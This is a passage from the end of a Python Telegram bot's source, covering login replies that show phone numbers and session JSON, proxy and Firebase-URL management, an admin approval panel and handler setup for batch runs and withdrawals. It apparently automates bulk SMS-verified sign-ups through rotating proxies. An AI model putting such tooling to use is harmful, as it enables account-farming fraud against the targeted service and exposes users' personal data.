                f"🎉 **Login Successful!** ✨\n━━━━━━━━━━━━━━━━━━━━━━\n"
                f"📱 Mobile: `{phone}`\n🆔 Customer ID: `{session.get('customerId')}`\n\n"
                f"```json\n{txt_json}\n```", parse_mode="Markdown")
            context.user_data.pop("manual", None); return
    await update.message.reply_text("🤷 Use keyboard buttons.", reply_markup=main_keyboard(chat_id))

# ─── CALLBACKS ───
async def fb_del_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    data = q.data or ""; urls = load_firebase_urls()
    if data == "fb_del_all": clear_firebase_urls(); await q.edit_message_text("🗑 All removed."); return
    if data.startswith("fb_del:"):
        try: idx = int(data.split(":", 1)[1])
        except ValueError: await q.edit_message_text("❌ Invalid."); return
        if 0 <= idx < len(urls):
            removed = urls.pop(idx); save_firebase_urls(urls)
            await q.edit_message_text(f"🗑 Removed `{_short(removed)}`\nRemaining: *{len(urls)}*", parse_mode="Markdown")

async def proxy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    data = q.data or ""
    if not is_admin(q.from_user.id): await q.edit_message_text("🚫 Admin only."); return
    if data == "px:add":
        context.user_data["awaiting_proxy_add"] = True
        await q.edit_message_text(
            "📥 Send one or more proxies, one per line:\n"
            "• `http://user:pass@host:port`\n• `socks5://host:port`\n• `host:port`\n• `host:port:user:pass`\n\n"
            "Send `/cancel` to abort.", parse_mode="Markdown"); return
    if data == "px:clear": proxy_clear(); await q.edit_message_text("🧹 All proxies cleared."); return
    if data == "px:rm":
        plist = proxy_list()
        if not plist: await q.edit_message_text("No proxies to remove."); return
        rows = []
        for i, p in enumerate(plist[:20]):
            rows.append([InlineKeyboardButton(f"❌ {mask_proxy(p)}", callback_data=f"px:del:{i}")])
        rows.append([InlineKeyboardButton("◀️ Back", callback_data="px:back")])
        await q.edit_message_text("Pick to remove:", reply_markup=InlineKeyboardMarkup(rows)); return
    if data.startswith("px:del:"):
        idx = int(data.split(":")[2]); ok, msg = proxy_remove(idx); plist = proxy_list()
        body = (f"🗑 Removed: `{mask_proxy(msg)}`\n" if ok else f"❌ {msg}\n") + f"Remaining: *{len(plist)}*"
        await q.edit_message_text(body, parse_mode="Markdown"); return
    if data == "px:back":
        plist = proxy_list(); lines = [f"🌐 *Proxies:* {len(plist)}"]
        if plist:
            for i, p in enumerate(plist[:20], 1): lines.append(f"{i}. `{mask_proxy(p)}`")
        else: lines.append("_None configured._")
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("➕ Add", callback_data="px:add"),
             InlineKeyboardButton("🗑 Remove", callback_data="px:rm")],
            [InlineKeyboardButton("🧹 Clear ALL", callback_data="px:clear")],
        ])
        await q.edit_message_text("\n".join(lines), parse_mode="Markdown", reply_markup=kb); return

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    data = q.data or ""; uid = q.from_user.id if q.from_user else 0
    if not is_admin(uid): await q.edit_message_text("🚫 Admin only."); return
    if data == "adm:close": await q.edit_message_text("Closed."); return
    if data == "adm:clear_fb":
        await q.edit_message_text("⚠️ *Clear ALL Firebase URLs?*", parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("✅ Yes, clear", callback_data="adm:clear_fb_yes"),
                InlineKeyboardButton("❌ Cancel", callback_data="adm:panel")]])); return
    if data == "adm:clear_fb_yes":
        clear_firebase_urls()
        await q.edit_message_text("🔥 *All Firebase URLs cleared.*", parse_mode="Markdown", reply_markup=admin_keyboard()); return
    if data.startswith("adm:ok:"):
        target = int(data.split(":")[2]); rec = bot_users.get(target) or {"name": "Unknown", "username": ""}
        rec["approved"] = True; rec["banned"] = False; bot_users[target] = rec; save_bot_users()
        await q.edit_message_text(f"✅ Approved `{target}` ({rec.get('name')})", parse_mode="Markdown")
        try: await context.bot.send_message(target, "✅ *Approved!* Send /start", parse_mode="Markdown")
        except Exception: pass
        return
    if data.startswith("adm:no:"):
        target = int(data.split(":")[2]); rec = bot_users.get(target) or {}
        rec["banned"] = True; rec["approved"] = False; bot_users[target] = rec; save_bot_users()
        await q.edit_message_text(f"🚫 Banned `{target}`", parse_mode="Markdown")
        try: await context.bot.send_message(target, "🚫 Your access request was rejected.")
        except Exception: pass
        return
    if data.startswith("adm:users:") or data.startswith("adm:pending:"):
        page = int(data.split(":")[2]); pending_only = data.startswith("adm:pending:")
        items = []
        for u_id, rec in sorted(bot_users.items(), key=lambda x: -x[1].get("joined_at", 0)):
            if pending_only and (rec.get("approved") or rec.get("banned")): continue
            flag = "🚫" if rec.get("banned") else ("✅" if rec.get("approved") else "⏳")
            uname = f"@{rec.get('username')}" if rec.get("username") else "—"
            items.append(f"{flag} `{u_id}` — {rec.get('name','?')} ({uname})")
        page_size = 15; total_pages = max(1, (len(items) + page_size - 1) // page_size)
        page = max(0, min(page, total_pages - 1))
        chunk = items[page * page_size:(page + 1) * page_size]
        title = "⏳ Pending" if pending_only else "👥 Users"
        body = f"{title} ({len(items)})\npage {page+1}/{total_pages}\n\n" + ("\n".join(chunk) if chunk else "_empty_")
        nav = []; prefix = "adm:pending" if pending_only else "adm:users"
        if page > 0: nav.append(InlineKeyboardButton("‹ Prev", callback_data=f"{prefix}:{page-1}"))
        if page < total_pages - 1: nav.append(InlineKeyboardButton("Next ›", callback_data=f"{prefix}:{page+1}"))
        rows = [nav] if nav else []
        rows.append([InlineKeyboardButton("🛠 Panel", callback_data="adm:panel")])
        await q.edit_message_text(body, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(rows)); return
    if data == "adm:panel":
        pending = sum(1 for u in bot_users.values() if not u.get("approved") and not u.get("banned"))
        await q.edit_message_text(f"🛠 *Admin Panel*\nUsers: *{len(bot_users)}* · Pending: *{pending}*",
                                  parse_mode="Markdown", reply_markup=admin_keyboard()); return
    if data in ("adm:approve", "adm:ban", "adm:unban"):
        context.user_data["adm_action"] = data.split(":")[1]
        await q.edit_message_text(f"Send the *user id* to *{data.split(':')[1]}*\n(or /cancel)", parse_mode="Markdown"); return

# ─── MAIN ───
def main():
    active_sessions.clear()
    load_bot_users(); load_stale(); load_done_phones(); load_proxies_into_memory()

    def _exc_handler(loop, context):
        msg = context.get("message", "")
        if any(x in msg for x in ("GeneratorExit", "Task was destroyed", "never retrieved")): return
        loop.default_exception_handler(context)
    try:
        loop = asyncio.get_event_loop(); loop.set_exception_handler(_exc_handler)
    except Exception: pass

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(MessageHandler(
        filters.Regex(
            r"^(🚀 Run Batch|✍️ Manual|📊 Status|"
            r"➕ Add Firebase|📋 List Firebase|➖ Remove Firebase|"
            r"🌐 Proxies|📤 Withdraw|🚪 Reset|🛠 Admin Panel|🛑 Stop Batch)$"),
        button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, free_text_handler))
    app.add_handler(CallbackQueryHandler(fb_del_callback, pattern=r"^fb_del"))
    app.add_handler(CallbackQueryHandler(proxy_callback, pattern=r"^px:"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern=r"^adm:"))
    log.info(f"🌐 v5 ready · proxies={len(PROXY_LIST)} · name={SIGNUP_NAME} · sms_wait={int(SMS_WAIT_TIMEOUT)}s")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()